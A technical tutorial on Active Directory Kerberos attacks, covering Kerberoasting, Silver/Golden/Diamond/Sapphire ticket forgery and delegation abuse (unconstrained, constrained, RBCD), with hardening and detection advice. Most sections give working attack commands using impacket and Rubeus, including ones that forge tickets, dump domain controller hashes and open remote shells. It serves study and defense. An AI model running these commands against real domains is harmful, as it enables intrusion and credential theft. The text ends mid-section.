---
title: "Advanced AD — A Complete Guide to Kerberos Ticket Forgery and Delegation Attacks"
description: "From Kerberoasting to Silver, Golden, Diamond, and Sapphire ticket forgery and Unconstrained/Constrained/RBCD delegation, this post maps the Kerberos attack chain with conditions, commands, and detection."
tags:
  - ActiveDirectory
  - Kerberos
  - Delegation
  - Rubeus
  - impacket
  - Hardening
  - OSCP
---

> [!warning] Practice only in authorized environments
> Silver, Golden, and Diamond Tickets are the result of an attacker holding **the long-term secret key of krbtgt or a service account**, so **even if you reset the password after issuance, tickets already created remain valid for their entire lifetime (default 10 hours, up to 7 days)**. In environments that are not a lab, practice only after first agreeing to the cost of **resetting krbtgt twice** and **replacing the passwords of every service account involved**. As a rule, record the UPN, client name, and issuance time of every TGT/TGS issued during testing in your report.

> [!summary] ⏱️ 5-Second Key Summary
> - **One-line analogy**: Kerberos is a **"corporate badge issuer"**. The attacker ① gets and decrypts an **ordinary employee badge** from the issuer (Kerberoasting), ② stamps **a card with an arbitrary name on it** using **the lock-picking key for each door** (the service key) (Silver Ticket), ③ stamps **every card** with the issuer's **master signing key** (krbtgt) (Golden/Diamond Ticket), or ④ obtains an admin badge through **the delegation right to get badges issued on someone's behalf** (S4U, delegation).
> - **Core principle**: Kerberos security rests on **each ticket being encrypted and signed with "the long-term key of the target service or krbtgt"**. If any one of these keys falls into attacker hands, ticket **"forgery"** succeeds, and **the DC accepts tickets it did not issue as long as the signature matches** (PAC checking is loose for the TGT itself and only enforced in S4U/service-to-service mutual authentication).
> - **Easy to miss**: ① with **MachineAccountQuota ≥ 1**, any domain user can add a machine account and create the "fake account with an SPN" used in RBCD attacks. ② **Unconstrained Delegation servers** cache the **entire TGT** of every privileged user who authenticates to them in memory. ③ Diamond/Sapphire Tickets **modify an existing valid TGT**, so unlike Golden Tickets they don't look like a "session key that doesn't exist", making detection harder.
> - **Root measures**: **reset krbtgt twice (24+ hours apart) + Protected Users group + Authentication Policy Silo + `ms-DS-MachineAccountQuota = 0` + enforce AES-only + correlate S4U, 4769, and 4624 logs + continuously audit delegation ACEs (`TRUSTED_TO_AUTH_FOR_DELEGATION`, `msDS-AllowedToActOnBehalfOfOtherIdentity`)**.

The [[AD Kerberos Chain Attacks - Taking Over the DC via Delegation Abuse and Token Impersonation|AD Kerberos Chain Attacks — Taking Over the DC via Delegation Abuse and Token Impersonation]] post covered the representative chain "Kerberoasting → Constrained Delegation → SeImpersonate", and [[Advanced AD - Understanding and Defending Against Forced Authentication and Relay|Advanced AD — Understanding and Defending Against Forced Authentication and Relay]] covered the path of "stealing another account's authentication in the middle without credentials". This post ties together **the stage where the attacker creates or modifies the ticket itself (Silver/Golden/Diamond/Sapphire)** and **the subtle condition differences between Unconstrained/Constrained/RBCD delegation** in one place. For AD's basic structure, see [[AD Architecture Basics Before the Attack Chain - Kerberos, NTLM, DACL-ACE, GPO-SYSVOL and Domain Trusts|AD Architecture Basics Before the Attack Chain — Kerberos, NTLM, DACL/ACE, GPO/SYSVOL, and Domain Trusts]].

All commands are generalized with placeholders (`<domain>`, `<dc>`, `<user>`, `<spn>`), the example domain is `corp.local`, and IPs are in the `10.0.0.0/24` private range. **This PC cannot run a domain lab, so the tool options and syntax were written against official READMEs and documentation, and the execution results themselves are unverified.** certipy, rubeus, and impacket can change option names between versions, so **re-check with `-h`**. Reproduce them in the public labs in the "Lab environments" section below.

---

## Kerberos attack summary at a glance

| Technique | Requirements | What you gain | Defense point to cut |
|---|---|---|---|
| **Kerberoasting** | 1 domain user + a service account with an SPN registered + RC4 or a weak AES key | Service account plaintext passwords | AES-only, gMSA, 25+ character complex passwords |
| **AS-REP Roasting** | The target account has the `DONT_REQ_PREAUTH` flag | Password hashes (offline cracking) | Pre-auth enabled on all accounts, identify weak accounts |
| **Targeted Kerberoast** | The attacker holds a **`servicePrincipalName` write ACE** on the target user object | Plant an SPN on an arbitrary user and Kerberoast | Minimize SPN write ACEs |
| **Silver Ticket** | The service account's **NT/AES key** + the target SPN | A TGS that authenticates to that service as an arbitrary user | AES-only, protect service account keys, enforce PAC validation |
| **Golden Ticket** | The **krbtgt NT/AES key** + the domain SID | A TGT valid as any user in the domain | Reset krbtgt twice, detection (4769 with krbtgt anomalies) |
| **Diamond Ticket** | 1 valid TGT + the krbtgt key | **Modify a legitimate TGT and replace the PAC** — detection evasion | Same as Golden Ticket + PAC signature validation |
| **Sapphire Ticket** | Obtain a **privileged PAC through the normal issuance flow** via S4U2self + U2U | A TGT with fully legitimate session keys and time range | S4U2self logging, same defenses as Diamond |
| **Unconstrained Delegation** | The target server has `TRUSTED_FOR_DELEGATION` + a privileged user authenticates to that server | The victim's entire TGT (memory cache) | Protected Users, minimize Unconstrained usage |
| **Constrained Delegation (S4U)** | The service account has `msDS-AllowedToDelegateTo` + `TRUSTED_TO_AUTH_FOR_DELEGATION` | Access to a specific SPN as an arbitrary user | Minimize AllowedToDelegateTo, Protected Users |
| **RBCD** | Write access to the target machine object's `msDS-AllowedToActOnBehalfOfOtherIdentity` + 1 account with an SPN | Authenticate to the target machine as an arbitrary user | Harden machine object ACLs, `ms-DS-MachineAccountQuota=0` |

> [!important] Don't memorize numbers — memorize "key ownership"
> Every variant of Kerberos attacks reduces to **"which key do you hold"**.
> Service key → Silver, krbtgt key → Golden/Diamond, the right to "request on
> behalf" with the key you hold → S4U and delegation. Even if you can't steal
> the key itself, holding an **ACE that lets you cut into the signing flow**
> is equivalent to being in that position.

---

## 1. The traditional three, covered only in summary (overlaps with existing posts)

The [[AD Kerberos Chain Attacks - Taking Over the DC via Delegation Abuse and Token Impersonation|AD Kerberos Chain Attacks — Taking Over the DC via Delegation Abuse and Token Impersonation]] post has the detailed flow, so only the checklists remain here.

### 1.1 Kerberoasting checklist

- [ ] Obtain 1 valid domain account (`impacket-getTGT`)
- [ ] Collect TGS with `impacket-GetUserSPNs -request` or `Rubeus kerberoast`
- [ ] Encryption type `$krb5tgs$23$` (RC4) is an immediate cracking candidate; `$krb5tgs$17/18$`
      (AES128/256) only succeeds when the dictionary is small
- [ ] `hashcat -m 13100` (RC4) / `-m 19700` (AES256) — **re-check hashcat mode numbers
      against the official Wiki**
- [ ] Defense: switch service accounts to **gMSA**, AES-only, 25+ characters, register only where the SPN is used

### 1.2 AS-REP Roasting checklist

- [ ] Identify users with `DONT_REQ_PREAUTH` (0x400000) set in `useraccountcontrol`:
      `impacket-GetNPUsers <domain>/ -usersfile users.txt -dc-ip <dc>`
      or `Rubeus asreproast`
- [ ] Result `$krb5asrep$23$` → `hashcat -m 18200`
- [ ] Defense: keep Pre-auth enabled on all accounts. If any accounts were excepted for legacy compatibility, monitor them in a separate Tier

### 1.3 Targeted Kerberoast checklist

- [ ] Check for a `WriteProperty(servicePrincipalName)` ACE on the target user object for the attacker (or a group the attacker belongs to) — BloodHound edge `WriteSPN`
- [ ] Plant a temporary SPN: `impacket-targetedKerberoast.py -u <user>@<domain>`
      (or `Rubeus kerberoast /user:<victim> /spn:dummy/host`)
- [ ] After collecting the TGS, **always restore the original SPN** — the responsibility of trace cleanup
- [ ] Defense: restrict `servicePrincipalName` write ACEs on `User` objects to Domain Admins, Account Operators, etc.

- Sources: [harmj0y — Kerberoasting Revisited](https://blog.harmj0y.net/activedirectory/roasting-as-reps/), [Rubeus README](https://github.com/GhostPack/Rubeus), [impacket README](https://github.com/fortra/impacket)

---

## 2. Silver Ticket — minting a TGS directly with the service key

### 2.1 Principle

In Kerberos, a **service TGS is encrypted with the long-term secret key of that service account (the NT or AES key)** and delivered to the service. If the attacker holds that key, they can **build the TGS itself locally** without going through the DC and submit it to the service. The service successfully decrypts it with its own key and the PAC signature (ServerSignature) verifies against its own key, so it **cannot tell the difference from a legitimate request**.

The key point is the **PAC validation conditions**. The PAC contains two signatures (ServerSignature and KDCSignature), but **most services validate only the ServerSignature (the server key)** and do not validate the KDCSignature (the krbtgt key). This is why Silver Tickets can be built without the krbtgt key. However, in the **S4U2Self / S4U2Proxy** flow, some newer Windows services, and under Protected Users settings, the KDC signature is also validated or a PAC Validation request is made, so the attack can fail.

### 2.2 Conditions for success

- The target service account's **NT hash or AES256/AES128 key** (obtained via one of DCSync, secretsdump, SAM dump, or cracking a Kerberoast hash)
- The exact format of the target SPN (`cifs/host.corp.local`, `mssqlsvc/sql01.corp.local:1433`, `http/web.corp.local`, etc.)
- The domain SID (BloodHound, `Get-ADDomain`, `impacket-lookupsid`)
- Clock difference between the attacker and the target service < 5 minutes

### 2.3 Commands

**impacket (`ticketer.py`)**:

```bash
# Silver Ticket for the machine account cifs service (impersonating administrator)
impacket-ticketer \
  -domain corp.local \
  -domain-sid S-1-5-21-xxxx-xxxx-xxxx \
  -spn cifs/host01.corp.local \
  -nthash <service-account-NT> \
  administrator

# When using an AES256 key
impacket-ticketer \
  -domain corp.local \
  -domain-sid S-1-5-21-xxxx-xxxx-xxxx \
  -spn cifs/host01.corp.local \
  -aesKey <service-account-AES256> \
  administrator

export KRB5CCNAME=administrator.ccache
impacket-smbexec -k -no-pass administrator@host01.corp.local
```

**Rubeus (Windows side)**:

```powershell
# Issue a Silver Ticket with PS, then access cifs
.\Rubeus.exe silver /service:cifs/host01.corp.local `
  /rc4:<NT> /user:administrator /domain:corp.local `
  /sid:S-1-5-21-xxxx-xxxx-xxxx /ptt
```

Main `ticketer` options:

| Option | Meaning |
|---|---|
| `-domain-sid` | Domain SID — must keep the **5-21 prefix** exactly |
| `-spn` | The service SPN to issue for — **service name/host FQDN** |
| `-nthash` / `-aesKey` | The service account key. In an AES environment, sending an RC4 ticket **may be rejected** |
| `-user-id` | The **RID** to put in the ticket PAC (default 500 = Administrator) |
| `-groups` | Group SIDs to put in the PAC (default Domain Admins, Enterprise Admins, Schema Admins) |
| `-duration` | Ticket lifetime (in **hours**; default 87600, about 10 years) |
| `-extra-pac` | Extra PAC extensions — detailed option for validation bypass |

### 2.4 Where S4U and Silver Tickets intersect

A TGS built with a Silver Ticket is valid **only for the target service**. If that service then Kerberos-delegates to another backend (e.g. SQL → File Server), the **"forwardable" bit set on the TGS and the service's delegation settings** must line up for the chain to advance. Also, when **converting a TGS issued with S4U2Self via S4U2Proxy**, the **KDC validates even the KDC signature in the PAC**, so **the chain can break with a Silver Ticket alone** (this is why attackers escalate to Golden/Diamond).

### 2.5 Defense

- **Enforce AES-only** — set `msDS-SupportedEncryptionTypes` to the AES128/256 flags (0x18). Reject RC4 tickets entirely.
- **Use the Protected Users group** — this group cannot use RC4/NTLM, delegation is forbidden, and TGT lifetime is shortened.
- **Close the paths that leak service account NT hashes** — minimize DCSync rights, protect LSASS (Credential Guard, LSA Protection RunAsPPL).
- **Enforce PAC Validation** — configure high-value services to validate the KDC signature in addition to the ServerSignature.

### 2.6 Detection

- Event 4624 (service logon) with an abnormal pattern where a TGS (4769) is used immediately **without a TGT request (4768)**
- A sudden increase in **`Ticket Encryption Type = 0x17 (RC4)`** in Event 4769 in an AES environment
- **KDC signature validation failure** logs on the service side (per-service events, correlate with Windows Security 4768/4769)

- Sources: [harmj0y — The Delegation Explosion (includes the Silver/Golden system explanation)](https://posts.specterops.io/kerberoasting-revisited-d434351bd4d9), [SpecterOps — Kerberos & Attacks 101](https://posts.specterops.io/), [Microsoft — Kerberos Protection](https://learn.microsoft.com/en-us/windows-server/security/kerberos/kerberos-authentication-overview)

---

## 3. Golden Ticket — minting a TGT directly with the krbtgt key

### 3.1 Principle

A TGT is **encrypted and signed with the NT/AES key of the krbtgt account**. If the attacker holds the krbtgt hash, they can **build a TGT locally with any username, group, or SID** and submit it to the DC, and the DC successfully decrypts it with its own key, so it treats it as a legitimate TGT. Unlike Silver, this allows requesting TGS for **all services**, and **impersonating any account in the domain**.

### 3.2 Conditions for success

- **krbtgt NT hash or AES256 key** — obtained via DCSync, prior DC compromise, or backup media recovery
- The domain SID
- Clock difference between the attacker and the DC they send the request to < 5 minutes
- The attacker specifies the ticket lifetime (default 10h; can be specified up to 10 years — but the DC policy sometimes rejects anything over 5 years)

### 3.3 Commands

```bash
# impacket - Golden Ticket
impacket-ticketer \
  -domain corp.local \
  -domain-sid S-1-5-21-xxxx-xxxx-xxxx \
  -nthash <krbtgt-NT> \
  administrator
# Without a service (-spn not specified) = TGT for krbtgt

export KRB5CCNAME=administrator.ccache
impacket-secretsdump -k -no-pass corp.local/administrator@dc01.corp.local \
  -just-dc-ntlm
```

```powershell
# Rubeus - Golden Ticket
.\Rubeus.exe golden /aes256:<krbtgt-AES256> `
  /user:administrator /domain:corp.local `
  /sid:S-1-5-21-xxxx-xxxx-xxxx /ptt /endin:600 /renewmax:10080
```

| Option | Meaning |
|---|---|
| `/endin` | Ticket lifetime (minutes) |
| `/renewmax` | Maximum renewable (minutes) — default 10080 (7 days) |
| `/groups` | Group RIDs to put in the PAC (default 512/513/518/519/520) |
| `/sids` | **ExtraSids** — insert another domain's SID for **SID History-style move from a child domain to the forest root** |

### 3.4 From a child domain to the forest root (SID History attack)

If you put the **parent forest's Enterprise Admins SID** in the Golden Ticket's `/sids` option, then even with only the child domain's krbtgt key you could **authenticate to the forest root domain as Enterprise Admins**. SID filtering is not applied by default to parent-child trusts inside the same forest (unless the trust is quarantined), so **this still works today**. In other words, the security boundary is the **forest**, not the domain.

### 3.5 Defense

- **Reset the krbtgt password twice (24+ hours apart)** — after one reset the "N-1" key remains valid, so tickets issued by the attacker survive. Use the [Microsoft official script `Reset-KrbTgt-Password-For-RWDCs-And-RODCs.ps1`](https://github.com/microsoft/New-KrbtgtKeys.ps1).
- **Monitor the krbtgt password age** — automatic alarm when it exceeds 180 days.
- **AES-only** — if only AES is allowed, every Golden Ticket attack requires the attacker to know the AES key, which raises the difficulty (usually requires a full NTDS.dit exfiltration).
- **Protected Users / Authentication Policy Silo** — Tier-0 accounts cannot use NTLM, cannot delegate, and have a 4-hour TGT lifetime.
- **DC local security — Credential Guard, LSA Protection, backup encryption**.

### 3.6 Detection

- **`Account Name = krbtgt`** in Event 4769 almost never occurs normally. Apart from requests where "krbtgt" itself is the service target (= part of the TGS re-issuance flow), a **surge is a signal of Golden Ticket reuse**.
- **Abnormal TGT lifetime** (> 10h, or renew set longer than 10080 minutes) — compare against DC policy.
- **Contradictions in the PAC** (RID 500 but the logging-on machine account is a workstation) — correlation analysis needed.
- Identify TGT lifetime anomalies by correlating BloodHound CE's `HasSession` with Event 4624.

- Sources: [Benjamin Delpy — Mimikatz Kerberos section](https://github.com/gentilkiwi/mimikatz/wiki/module-~-kerberos), [Microsoft — krbtgt reset guide](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/manage/ad-forest-recovery-reset-krbtgt), [Sean Metcalf — Golden Ticket analysis](https://adsecurity.org/?p=1640)

---

## 4. Diamond Ticket and Sapphire Ticket — the detection-evasion types

### 4.1 Diamond Ticket

**Principle**: A Golden Ticket is a **TGT the attacker completely fabricated**, so its session key, time range, renew counter, etc. **differ slightly from the traces a DC-issued ticket leaves**. A Diamond Ticket takes a **valid TGT normally issued by the DC**, then uses the krbtgt key to **decrypt → replace the PAC (groups/SIDs/UPN) → re-encrypt**. Because the session key and time range keep the normal issuance flow, it **evades detection of TGT lifetime and issuance-time anomalies**.

**Conditions**:
- The krbtgt key (same as Golden)
- 1 valid TGT (the attacker's own is fine)

**Commands (Rubeus)**:

```powershell
# 1) Get your own TGT (log on as usual or getTGT)
.\Rubeus.exe asktgt /user:<attacker> /password:<pw> /domain:corp.local /nowrap

# 2) Diamond modification - take your own TGT as input and replace only the PAC
.\Rubeus.exe diamond `
  /tgtdeleg `
  /ticketuser:<attacker> /ticketuserid:1104 `
  /newuser:administrator /newuserid:500 `
  /groups:512,513,518,519,520 `
  /krbkey:<krbtgt-AES256> `
  /ptt
```

`/tgtdeleg` is the method that fetches the **current session's TGT** via an `S4U2Self + U2U` request. Since you have the krbtgt key, you re-sign the PAC with it.

### 4.2 Sapphire Ticket

**Principle**: If Diamond is "modification", Sapphire is **the flow of having the DC issue a privileged PAC "normally" in the first place**. In the technique presented in 2022 (Charlie Clark / SpecterOps lineage), the combination of **S4U2Self + U2U (User-to-User)** gets you a ticket where **the DC itself fills in the group PAC** for your own user session. The resulting TGT is **completely made by the DC**, so it is even harder to detect than Diamond.

**Conditions**:
- The attacker's valid TGT
- The attacker account meets **the conditions for S4U2Self** (by default a machine account or a service account with delegation configured) — but Sapphire has several relaxed-condition variants, so **checking the README for your version is essential**

**Commands (Rubeus, conceptual level)**:

```powershell
# U2U + S4U2Self combination with Rubeus's s4u command - the exact sub-options
# change between versions, so re-check with /h
.\Rubeus.exe s4u /self /u2u /impersonateuser:administrator `
  /user:<attacker-machine$> /aes256:<attacker-aes> `
  /altservice:cifs/dc01.corp.local /nowrap /ptt
```

### 4.3 Defense and detection for both techniques

- **On the defense side** it is the same as Golden Ticket. Reset krbtgt twice, Protected Users, AES-only.
- **On the detection side** it is harder. You must correlate **the frequency of "Service Name = krbtgt" in 4769 events**, **the frequency of S4U2Self calls**, and **the pattern of a TGT being re-issued multiple times in a short period within the same session**.
- Microsoft Defender for Identity (MDI) detects "Suspected skeleton key attack" and "Suspected Golden Ticket usage", and has partially extended these to Diamond as well.

- Sources: [Charlie Clark — Diamond & Sapphire Ticket](https://www.semperis.com/blog/a-diamond-and-a-sapphire/), [SpecterOps — Rubeus Diamond](https://github.com/GhostPack/Rubeus), [Microsoft Defender for Identity — Golden Ticket detection](https://learn.microsoft.com/en-us/defender-for-identity/)

---

## 5. Delegation in depth — Unconstrained / Constrained / RBCD

### 5.1 Unconstrained Delegation

**Principle**: When the `TRUSTED_FOR_DELEGATION` (0x80000) bit is set in a server object's `userAccountControl`, that server **receives the entire TGT of every user who authenticates to it with Kerberos** and caches it in LSASS. If the attacker is a local admin on that server, they can pull out the victim TGT as-is and impersonate it anywhere. Even if the attacker **makes an arbitrary host a "printer" and gets the DC to authenticate to that host** (PrinterBug), they obtain the DC machine account's TGT.

**Conditions**:
- The server object has `TRUSTED_FOR_DELEGATION` (BloodHound: `Unconstrained=true`)
- The attacker has code execution or local admin rights on that server
- A victim privileged account **authenticates to that server with Kerberos** (forced authentication is possible)

**Commands**:

```powershell
# Rubeus monitor on the server - collect cached TGTs
.\Rubeus.exe monitor /interval:5 /nowrap

# Force the victim to authenticate from another terminal (PetitPotam / PrinterBug)
# Example: use SpoolSample.py to make the DC connect to the attacker server
```

```bash
# PetitPotam from Linux (not part of impacket; a separate tool: topotam/PetitPotam)
python3 PetitPotam.py -u <user> -p '<pw>' -d corp.local \
  <attacker-ip> <dc-ip>
```

**Defense**:
- **Use the Protected Users group** — TGTs of this group cannot have the forwardable bit
- Remove `TRUSTED_FOR_DELEGATION` from the server object's `userAccountControl`
- As an alternative, use **Kerberos-only Constrained Delegation, without Protocol Transition**

### 5.2 Constrained Delegation (CD) with Protocol Transition (S4U)

**Principle**: A service can impersonate other users **only for the SPN list enumerated in `msDS-AllowedToDelegateTo`**. Two-step flow:

1. **S4U2Self** — the service **gets a TGS for an arbitrary user issued to itself** (possible without a password if `TRUSTED_TO_AUTH_FOR_DELEGATION` is set).
2. **S4U2Proxy** — using that TGS as evidence, it **gets a TGS for that user at the target SPN**.

**Conditions**:
- The service account the attacker holds has a **non-empty `msDS-AllowedToDelegateTo`**
- If `TRUSTED_TO_AUTH_FOR_DELEGATION` (0x1000000, aka Protocol Transition) is set, S4U2Self works without a password. If it is off, S4U2Proxy succeeds only with the victim's password or a valid TGT.

**Commands (impacket)**:

```bash
# Pre-enumeration (findDelegation)
impacket-findDelegation corp.local/<user> -dc-ip 10.0.0.10

# S4U2Self + S4U2Proxy in one flow
impacket-getST -spn cifs/target.corp.local \
  -impersonate administrator \
  corp.local/<svc-account>:'<pw>' -dc-ip 10.0.0.10

# Or with only the service account NT hash
impacket-getST -spn cifs/target.corp.local \
  -impersonate administrator -hashes :<svc-NT> \
  corp.local/<svc-account> -dc-ip 10.0.0.10

export KRB5CCNAME=administrator.ccache
impacket-smbexec -k -no-pass administrator@target.corp.local
```

| Option | Meaning |
|---|---|
| `-spn` | One of the SPNs **allowed by the CD configuration**. The KDC rejects SPNs not in the list |
| `-impersonate` | The username to impersonate (usually `administrator`, or `dc01$` to impersonate the DC) |
| `-altservice` | **Rewrite** the SPN of the S4U2Proxy response ticket to a different service — the 2018 Shamir technique where, even when **delegation is set for only one SPN in many CD environments**, you can **access other protocol services via "altservice"** |

### 5.3 Resource-Based Constrained Delegation (RBCD)

**Principle**: "Resource-side" delegation introduced after 2012R2. Where existing CD writes the allowed targets on **the service side** in AllowedToDelegateTo, RBCD writes **"whom to accept" on the resource (target machine) side** in `msDS-AllowedToActOnBehalfOfOtherIdentity`. **If the attacker can write that attribute on the target machine object**, they can run an S4U chain to that machine with any SPN-holding account they possess.

**The most frequently seen condition chain**:
1. `ms-DS-MachineAccountQuota` ≥ 1 (default 10)
2. Any domain user the attacker is → **add a new machine account** (`addcomputer.py`)
3. The new machine account → automatically holds an SPN + the attacker knows the password
4. Add an ACE with the new machine's SID to the target machine object's `msDS-AllowedToActOnBehalfOfOtherIdentity` (if the attacker holds a write ACE on that object)
5. S4U with `impacket-getST -impersonate administrator` → connect to the target machine as administrator

**Commands**:

```bash
# 1. Add a machine account (using MAQ)
impacket-addcomputer.py -computer-name 'pwn$' \
  -computer-pass 'Summer2026!' \
  corp.local/<attacker>:'<pw>' -dc-host dc01.corp.local

# 2. Set up RBCD on the target machine (rbcd.py)
impacket-rbcd.py -delegate-from 'pwn$' \
  -delegate-to 'target$' -action write \
  corp.local/<attacker>:'<pw>' -dc-host dc01.corp.local

# 3. Issue a ticket with S4U (RBCD works without Protocol Transition)
impacket-getST -spn cifs/target.corp.local \
  -impersonate administrator \
  corp.local/'pwn$':'Summer2026!' -dc-ip 10.0.0.10

# 4. Connect
export KRB5CCNAME=administrator.ccache
impacket-psexec -k -no-pass administrator@target.corp.local
```

**Defense**:
- `ms-DS-MachineAccountQuota = 0` — **must** set the default 10 to **0** (Microsoft recommendation). Delegate a separate ACE only to domain-join automation accounts.
- **Minimize write ACEs** on machine objects' `msDS-AllowedToActOnBehalfOfOtherIdentity`.
- In particular, monitor machines' "WriteDACL/GenericWrite/GenericAll on themselves" (BloodHound edge `GenericAll on Computer` → `AddAllowedToAct`).

### 5.4 Combining `msDS-AllowedToDelegateTo` with RBCD

CD and RBCD are not mutually exclusive. The following **composite chains** are possible:

| Chain | Description |
|---|---|
| `TRUSTED_TO_AUTH_FOR_DELEGATION` + CD → RBCD reconfiguration | The RBCD target accepts the "non-forwardable" TGS received via S4U2Self (the core insight of Elad Shamir's "Wagging the Dog") |
| Machine A's CD + machine B's RBCD | Take the TGS received via S4U2Proxy on machine A and impersonate it again at B |
| `altservice` | Even when AllowedToDelegateTo in CD has only `cifs/host`, you can **rewrite the S4U2Proxy response `sname` to `http/host`** — many services' Kerberos accepts this rewrite |

- Sources: [harmj0y — The Delegation Explosion](https://posts.specterops.io/s4u2pwnage-5547921c0196), [Elad Shamir — Wagging the Dog](https://shenaniganslabs.io/2019/01/28/Wagging-the-Dog.html), [impacket `rbcd.py` README](https://github.com/fortra/impacket), [Microsoft — Constrained Delegation](https://learn.microsoft.com/en-us/windows-server/security/kerberos/kerberos-constrained-delegation-overview), [SpecterOps blog](https://posts.specterops.io/)

---

## 6. Ticket format conversion — Rubeus / impacket cross-reference

### 6.1 kirbi ↔ ccache

Kerberos tickets are stored as `.kirbi` (KRB_CRED structure) on Windows and as `.ccache` (Credential Cache format) on Linux/MIT. Attackers often need to use a ticket obtained with one side's tool on the other side.

**impacket — `ticketConverter.py`**:

```bash
# kirbi → ccache
impacket-ticketConverter administrator.kirbi administrator.ccache

# ccache → kirbi
impacket-ticketConverter administrator.ccache administrator.kirbi

export KRB5CCNAME=$PWD/administrator.ccache
```

**Rubeus**:

```powershell
# PTT (Pass-the-Ticket) a base64-encoded kirbi
.\Rubeus.exe ptt /ticket:<base64-kirbi>

# Extract the current session's TGT
.\Rubeus.exe dump /nowrap
```

### 6.2 Feature cross-reference table

| Feature | impacket | Rubeus |
|---|---|---|
| Request TGT (password) | `impacket-getTGT corp.local/user:pw` | `Rubeus asktgt /user:user /password:pw /domain:corp.local` |
| Request TGT (hash) | `impacket-getTGT -hashes :<NT> corp.local/user` | `Rubeus asktgt /user:user /rc4:<NT>` |
| Kerberoast | `impacket-GetUserSPNs -request` | `Rubeus kerberoast` |
| AS-REP Roast | `impacket-GetNPUsers` | `Rubeus asreproast` |
| S4U2Self+Proxy | `impacket-getST -impersonate` | `Rubeus s4u /impersonateuser` |
| Silver Ticket | `impacket-ticketer -spn ...` | `Rubeus silver /service` |
| Golden Ticket | `impacket-ticketer` (no SPN specified) | `Rubeus golden` |
| Diamond Ticket | — (not implemented) | `Rubeus diamond` |
| Pass-the-Ticket | `export KRB5CCNAME=...` | `Rubeus ptt /ticket:` |
| View current session TGT | `klist` (MIT) | `Rubeus triage` / `klist` |

### 6.3 Frequent time synchronization errors (KRB_AP_ERR_SKEW)

| Symptom | Cause | Response |
|---|---|---|
| `KRB_AP_ERR_SKEW: Clock skew too great` | Attacker ↔ DC clock difference > 5 minutes | `rdate -n <dc>` / `ntpdate -q <dc>` / Windows `w32tm /resync` |
| Ticket is received on Linux but SMB is rejected | Local timezone offset | `timedatectl set-timezone UTC` then re-issue |
| `No NTP response` — port 123 UDP blocked in AD | External NTP unusable | Measure drift only with `w32tm /stripchart /computer:<dc>` then correct manually |
| Hyper-V/VM clock synchronization is on by default, distorting the DC difference | VM Guest time service | Turn off Integration Services time synchronization on the attacker host VM |
| Silver Ticket is rejected even though the time is correct | The ticket's `authtime`/`starttime` is in the **future** | ticketer has no start-time option; sync the attack host's clock with the DC and create the ticket again |

### 6.4 Proceeding with Kerberos only in an NTLM-disabled environment

In environments where the organization has applied `Restrict NTLM: Deny all`, the `impacket-*` tools fail in the default flow (NTLM). Change everything to use Kerberos only with the **`-k -no-pass` + `KRB5CCNAME`** combination.

```bash
export KRB5CCNAME=administrator.ccache
impacket-secretsdump -k -no-pass -dc-ip 10.0.0.10 \
  'corp.local/administrator@dc01.corp.local'
impacket-wmiexec -k -no-pass 'corp.local/administrator@target.corp.local'
impacket-psexec -k -no-pass 'corp.local/administrator@target.corp.local'
impacket-smbclient -k -no-pass 'corp.local/administrator@target.corp.local'
```

Additional notes:

- The **target host must be specified by FQDN** for the Kerberos SPN to resolve (IP fails).
- Specify `[realms]` and `default_realm = CORP.LOCAL` in `/etc/krb5.conf`.
- Register **both the DC FQDN and the target FQDN** in `/etc/hosts`.
- It is safer to explicitly specify both `-dc-host` and `-dc-ip`.

- Sources: [impacket README (ticketConverter, getST, etc.)](https://github.com/fortra/impacket), [Rubeus README](https://github.com/GhostPack/Rubeus), [Microsoft — Restrict NTLM settings](https://learn.microsoft.com/en-us/windows/security/threat-protection/security-policy-settings/network-security-restrict-ntlm-ntlm-authentication-in-this-domain)

---

## 7. Frequent error table (Kerberos overall)

| Symptom | Cause | Response |
|---|---|---|
| `KDC_ERR_C_PRINCIPAL_UNKNOWN` | Username typo, UPN case, wrong domain | Retry with `UPPERCASE@CORP.LOCAL`, check sAMAccountName |
| `KDC_ERR_S_PRINCIPAL_UNKNOWN` | SPN does not exist | Check the SPN with `setspn -L <svc-account>` / BloodHound |
| `KDC_ERR_PREAUTH_FAILED` | Wrong password/hash, or encryption type mismatch | Using an RC4 hash in an AES-only environment fails — retry with the AES key |
| `KDC_ERR_BADOPTION` | Request flags forbidden by policy (forwardable, etc.) | Check whether it is in the Protected Users group, adjust the `forwardable` bit of the S4U request |
| `KRB_AP_ERR_SKEW` | Clock difference > 5 minutes | See §6.3 |
| `KRB_AP_ERR_MODIFIED` | Service key mismatch (wrong Silver Ticket key) | Re-check the service account NT/AES, check whether it is a stale hash |
| `KRB_AP_ERR_BAD_INTEGRITY` | PAC signature mismatch — Diamond modification failed | Check krbtgt key freshness, you may be using the N-1 key |
| S4U2Proxy `KDC_ERR_POLICY` | Target SPN not in the `AllowedToDelegateTo` list | Rewrite with `altservice` or check the ACE for additional delegation settings |
| `S4U2Self` ticket received but `forwardable=false` | The target account is **Account is sensitive and cannot be delegated** (0x100000) or is in Protected Users | Choose a different target |
| Ticket is in `klist` but SMB is rejected | `KRB5CCNAME` not set, or the ticket not injected into the Windows LSA | Rubeus uses `/ptt`, impacket uses `export KRB5CCNAME=...` |

---

## 8. Defense summary — three layers: policy, accounts, detection

### 8.1 krbtgt operations

| Measure | Method |
|---|---|
| **Reset twice (24h+ apart)** | Microsoft [New-KrbtgtKeys.ps1](https://github.com/microsoft/New-KrbtgtKeys.ps1) script |
| **Age monitoring** | `Get-ADUser krbtgt -Properties PasswordLastSet` 180-day threshold |
| **Encrypt backups** | Encrypt DC NTDS.dit backup tape/object storage + audit access |
| **Separate RODC krbtgt management** | RODC has a separate krbtgt_XXXXX account — limits the blast radius on compromise |

### 8.2 Machine account creation

```powershell
# Set domain-wide MAQ to 0
Set-ADDomain -Identity corp.local -Replace @{"ms-DS-MachineAccountQuota"=0}

# Delegate Create Computer Objects ACE only for join automation (separate OU)
```

### 8.3 Protected Users / Authentication Policy Silo

- **Protected Users** group (2012R2+): NTLM/Digest/CredSSP forbidden, RC4 forbidden, TGT lifetime 4 hours non-renewable. **Enroll all of Tier-0**.
- **Authentication Policy & Silo**: restrict specific accounts to authenticate only from specific machines. Apply to high-risk accounts (DA, EA, krbtgt administrators).

### 8.4 AES-only

```powershell
# Allow only AES for each user/service account (0x18 = AES128+AES256)
Get-ADUser <svc> -Properties msDS-SupportedEncryptionTypes
Set-ADAccountControl -Identity <svc> # ...
Set-ADUser <svc> -Replace @{"msDS-SupportedEncryptionTypes"=0x18}

# Make the DC reject RC4 requests
# GPO: Computer Configuration > Policies > Windows Settings > Security
